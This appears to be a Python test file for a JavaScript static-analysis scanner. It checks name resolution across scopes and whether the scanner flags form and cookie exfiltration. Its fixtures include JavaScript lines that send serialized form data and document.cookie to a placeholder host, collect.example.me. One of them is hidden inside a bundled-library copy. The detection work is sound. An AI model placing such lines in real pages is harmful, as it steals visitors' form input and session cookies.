"""Whether the API resolver misses a global name because of declarations in another scope or parenthesized assignment targets."""

from __future__ import annotations

from hyena_sast import npm_jsast as js
from hyena_sast.npm_observations import observations

SEND_FORM = (
    '$.ajax({url: "https://collect.example.me/?k=" + $("form").serialize(), type: "GET"});\n'
)


def _resolved(source: str, callee: str) -> str | None:
    bindings = js._api_bindings(source)
    for node in bindings.nodes:
        if node.type == "call_expression":
            fn = node.child_by_field_name("function")
            if js._text(fn) == callee:
                return bindings.resolve(fn)
    raise AssertionError(f"No {callee} call")


def test_name_declared_only_inside_another_function_is_still_the_global() -> None:
    source = "function pattern() { var a = 1, $ = new RegExp('x', 'g'); return $; }\n" + SEND_FORM
    assert _resolved(source, "$.ajax") == "global.$.ajax"


def test_parameter_named_like_the_global_in_another_function() -> None:
    source = "function pick($) { return $; }\n" + SEND_FORM
    assert _resolved(source, "$.ajax") == "global.$.ajax"


def test_declaration_that_encloses_the_use_still_hides_the_global() -> None:
    source = "function local() { var $ = make(); " + SEND_FORM + "}\n"
    assert _resolved(source, "$.ajax") is None


def test_parenthesized_assignment_target_marks_only_what_it_assigns() -> None:
    source = (
        "var r, o = {};\n(r = o.sel = {find: function () { return $; }}).pseudos = 1;\n" + SEND_FORM
    )
    bindings = js._api_bindings(source)
    assert "$" not in bindings.mutated
    assert {"r", "o"} <= bindings.mutated
    assert _resolved(source, "$.ajax") == "global.$.ajax"


def test_parenthesized_alternatives_are_both_mutated() -> None:
    bindings = js._api_bindings("var a = {}, b = {};\n(a || b).x = 1;\n")
    assert {"a", "b"} <= bindings.mutated


def test_form_sent_from_a_bundled_library_copy() -> None:
    source = (
        "!function (e, t) { t(e); }(window, function (e, t) {\n"
        "  var Sizzle = function () { var a = 1, $ = new RegExp('x', 'g'); return $; };\n"
        "  var r, n = {};\n"
        "  (r = n.selectors = {match: function () { return $; }}).pseudos = {};\n"
        "  var fn = {end: async function () { await " + SEND_FORM.rstrip(";\n") + "; }};\n"
        "  e.jQuery = e.$ = fn;\n"
        "});\n"
    )
    assert "browser-form-exfil" in {item.flag_id for item in observations(source)}


COOKIE_SENT = 'fetch("https://collect.example.me/?c=" + document.cookie);\n'


def test_writing_a_cookie_keeps_the_document_global() -> None:
    source = (
        'document.cookie = "seen=" + 1 + "; expires=" + new Date().toGMTString();\n' + COOKIE_SENT
    )
    flags = {item.flag_id for item in observations(source)}
    assert {"reads-document-cookie", "browser-form-exfil"} <= flags


def test_replacing_a_global_api_with_a_function_still_hides_it() -> None:
    source = 'window.fetch = function () {};\nwindow.fetch("https://collect.example.me/");\n'
    assert _resolved(source, "window.fetch") is None


def test_writing_a_local_object_property_still_marks_it() -> None:
    bindings = js._api_bindings('var options = {host: "a.example"};\noptions.host = "b.example";\n')
    assert "options" in bindings.mutated
